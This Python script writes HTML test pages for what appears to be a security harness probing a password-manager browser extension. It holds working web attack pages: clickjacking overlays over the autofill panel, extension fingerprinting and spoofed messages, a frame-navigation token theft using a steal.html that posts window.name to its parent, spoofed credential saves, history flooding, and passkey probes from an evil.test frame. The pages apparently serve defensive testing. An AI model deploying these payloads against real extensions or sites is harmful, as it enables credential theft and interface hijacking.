"""Writes the second batch of hostile pages (clickjacking, fingerprinting, save
spoofing, request flooding, panel-token hijack, passkey channel)."""
from pathlib import Path

PAGES = Path(__file__).with_name("pages")
FORM = ('<form id="f" method="post" action="/done"><input id="u" name="username" type="email" autocomplete="username" '
        'style="width:300px;height:30px;display:block;margin:8px 0"><input id="p" name="password" type="password" '
        'autocomplete="current-password" style="width:300px;height:30px;display:block;margin:8px 0">'
        '<button id="s" type="submit">Sign in</button></form>')
# The extension appends its host first and sets popover="manual" afterwards,
# so watch attribute changes too (a childList-only observer misses the panel).
WATCH = ('function onPanel(cb){const seen=new WeakSet();const check=()=>{for(const el of document.documentElement.children){'
         'if(el.tagName==="DIV"&&el.hasAttribute("popover")&&el.matches(":popover-open")&&!seen.has(el)){seen.add(el);cb(el);}}};'
         'new MutationObserver(check).observe(document.documentElement,{childList:true,subtree:true,attributes:true});'
         'setInterval(check,50);}')
HEAD = '<!doctype html><meta charset="utf-8"><title>{t}</title>'

pages = {
    "cj-popover.html": f"""{HEAD.format(t="cj popover")}<h1>Page popover over our panel (pointer-events:none, near-transparent)</h1>{FORM}
<div id="pv" popover="manual" style="position:fixed;inset:0;margin:0;width:100vw;height:100vh;background:rgba(255,255,255,0.01);border:0;pointer-events:none"></div>
<script>{WATCH} onPanel(()=>setTimeout(()=>{{document.getElementById("pv").showPopover();window.__covered=Date.now();}},100));</script>""",
    "cj-rootopacity.html": f"""{HEAD.format(t="cj root opacity")}<h1>Root element opacity after panel</h1>{FORM}
<script>{WATCH} onPanel(()=>setTimeout(()=>{{document.documentElement.style.opacity="0.02";window.__covered=Date.now();}},100));</script>""",
    "cj-rootfilter.html": f"""{HEAD.format(t="cj root filter")}<h1>Root filter after panel</h1>{FORM}
<script>{WATCH} onPanel(()=>setTimeout(()=>{{document.documentElement.style.filter="opacity(0.02)";window.__covered=Date.now();}},100));</script>""",
    "cj-bodycover.html": f"""{HEAD.format(t="cj body cover")}<h1>Ordinary max z-index overlay, pointer-events:none, opaque, over the panel</h1>{FORM}
<div id="cv" style="display:none;position:fixed;inset:0;z-index:2147483647;background:#fff;pointer-events:none">Click the blue button to continue</div>
<script>{WATCH} onPanel(()=>setTimeout(()=>{{document.getElementById("cv").style.display="block";window.__covered=Date.now();}},100));</script>""",
    "cj-vt.html": f"""{HEAD.format(t="cj view transition")}<h1>View transition while the panel is open</h1>{FORM}
<script>{WATCH} onPanel(()=>setTimeout(()=>{{if(document.startViewTransition){{window.__vt=1;document.startViewTransition(()=>new Promise(r=>setTimeout(r,4000)));}}}},900));</script>""",
    "fp.html": f"""{HEAD.format(t="fingerprint")}<h1>Extension fingerprinting and messaging probes</h1>{FORM}
<script>
window.__fp={{}};
const ID="hojebpmbiibhbhhkohgongojilojijmb";
__fp.chromeRuntime=typeof chrome!=="undefined"&&!!chrome.runtime;
__fp.sendMessage=typeof chrome!=="undefined"&&!!(chrome.runtime&&chrome.runtime.sendMessage);
try{{chrome.runtime.sendMessage(ID,{{type:"begin_browser"}},r=>{{__fp.sendReply=JSON.stringify(r||chrome.runtime.lastError);}});}}catch(e){{__fp.sendErr=String(e);}}
try{{chrome.runtime.connect(ID);__fp.connect="ok";}}catch(e){{__fp.connectErr=String(e);}}
for(const p of ["manifest.json","panel.html","icons/icon16.png","popup.html","psl-min.json","site-logos.json"]){{
  fetch("chrome-extension://"+ID+"/"+p).then(r=>{{__fp["fetch_"+p]=r.status;}},e=>{{__fp["fetch_"+p]="blocked";}});
}}
for(const m of [{{type:"begin_browser"}},{{command:"fill_current"}},{{command:"ui",op:"pull",token:"0".repeat(32)}},"lgk"])window.postMessage(m,"*");
setTimeout(()=>{{__fp.domHosts=[...document.documentElement.children].filter(e=>e!==document.head&&e!==document.body).map(e=>[...e.attributes].map(a=>a.name).join(","));
  __fp.attrSelector=!!document.querySelector("[data-localvault-field-icon]");}},2500);
window.collectPerf=()=>performance.getEntries().map(e=>e.name).filter(n=>n.startsWith("chrome-extension:"));
window.collectFrames=()=>window.length;
</script>""",
    "tok.html": f"""{HEAD.format(t="token hijack")}<h1>Navigate the panel frame before it reads its token</h1>{FORM}
<script>
window.__tok=[];window.__frames=[];
addEventListener("message",e=>{{if(e.data&&e.data.stolen!==undefined)__tok.push(e.data.stolen);}});
{WATCH} onPanel(el=>{{const tryIt=()=>{{const n=window.length;if(n>0){{try{{window.frames[n-1].location="https://bank.test/steal.html";__frames.push(n);}}catch(e){{__frames.push(String(e));}}}}else setTimeout(tryIt,0);}};tryIt();}});
</script>""",
    "steal.html": """<!doctype html><meta charset="utf-8"><script>parent.postMessage({stolen:window.name},"*");</script>""",
    "spoof-save.html": f"""{HEAD.format(t="save spoof")}<h1>Click anywhere once; then the page submits its own values</h1>{FORM}
<button id="any" type="button" style="width:200px;height:40px">Read article</button>
<script>
window.__spoof=(user,pass)=>{{document.getElementById("u").value=user;document.getElementById("p").value=pass;document.getElementById("f").addEventListener("submit",e=>e.preventDefault(),{{once:true}});document.getElementById("f").requestSubmit();setTimeout(()=>{{document.getElementById("f").style.display="none";}},300);}};
window.__spoofUntrusted=(user,pass)=>{{document.getElementById("u").value=user;document.getElementById("p").value=pass;document.getElementById("f").addEventListener("submit",e=>e.preventDefault(),{{once:true}});document.getElementById("f").dispatchEvent(new Event("submit",{{bubbles:true,cancelable:true}}));}};
// Self-timed run (?auto=ms&u=..&pw=..&mode=trusted|untrusted): the harness must not call
// page.evaluate here, because CDP evaluate grants the page a user activation.
(()=>{{const q=new URLSearchParams(location.search);if(!q.has("auto"))return;
setTimeout(()=>{{window.__activeAtSubmit=navigator.userActivation?[navigator.userActivation.isActive,navigator.userActivation.hasBeenActive]:null;
(q.get("mode")==="untrusted"?window.__spoofUntrusted:window.__spoof)(q.get("u"),q.get("pw"));}},Number(q.get("auto")));}})();
</script>""",
    "dos-hash.html": f"""{HEAD.format(t="dos hash")}<h1>Any page: hash changes in a loop (no login form, no user input)</h1>
<script>let n=0;window.__start=Date.now();window.__iv=setInterval(()=>{{location.hash="x"+(n++);if(Date.now()-__start>20000)clearInterval(__iv);}},250);</script>""",
    "dos-push.html": f"""{HEAD.format(t="dos push")}<h1>Any page: pushState in a loop (no login form, no user input)</h1>
<script>let n=0;window.__start=Date.now();window.__iv=setInterval(()=>{{history.pushState({{}},"","/dos-push.html?"+(n++));if(Date.now()-__start>20000)clearInterval(__iv);}},120);</script>""",
    "pk-hello.html": """<!doctype html><meta charset="utf-8"><title>passkey hello</title>
<script>
window.__pk={hello:[]};
addEventListener("lgk-passkey-hello",e=>{__pk.hello.push(String(e.detail));},true);
window.dispatchEvent(new CustomEvent("lgk-passkey-ready"));
window.dispatchEvent(new CustomEvent("lgk-passkey-hello",{detail:"f".repeat(32)}));
__pk.wrapped=String(navigator.credentials.get).includes("native code")?"native-looking":"wrapped";
</script><h1>passkey channel probe</h1>""",
    "pk-xo.html": """<!doctype html><meta charset="utf-8"><title>bank embeds evil</title><h1>bank.test top, evil.test frame with allow=publickey-credentials-get</h1>
<iframe id="fr" allow="publickey-credentials-get" src="https://evil.test/pk-get.html" style="width:600px;height:200px"></iframe>""",
    "pk-get.html": """<!doctype html><meta charset="utf-8"><title>pk get</title><button id="go" style="width:200px;height:50px">Sign in with passkey</button>
<script>window.__r=null;
document.getElementById("go").onclick=async()=>{try{const c=await navigator.credentials.get({publicKey:{challenge:new Uint8Array(32),rpId:location.hostname,timeout:6000}});window.__r="ok:"+c.type;}catch(e){window.__r="err:"+e.name+":"+String(e.message).slice(0,80);}};
window.__auto=async(rp)=>{try{await navigator.credentials.get({publicKey:{challenge:new Uint8Array(32),rpId:rp||location.hostname,timeout:3000}});return "ok";}catch(e){return "err:"+e.name+":"+String(e.message).slice(0,80);}};
window.__create=async()=>{try{await navigator.credentials.create({publicKey:{challenge:new Uint8Array(32),rp:{name:"x",id:location.hostname},user:{id:new Uint8Array(8),name:"u",displayName:"u"},pubKeyCredParams:[{type:"public-key",alg:-7}],timeout:3000}});return "ok";}catch(e){return "err:"+e.name+":"+String(e.message).slice(0,80);}};
if(location.hash==="#autocreate")setTimeout(async()=>{window.__act=navigator.userActivation?[navigator.userActivation.isActive,navigator.userActivation.hasBeenActive]:null;window.__r=await window.__create();},1000);
</script>""",
}
for name, body in pages.items():
    (PAGES / name).write_text(body + "\n", encoding="utf-8", newline="\n")
print(len(pages), "pages")
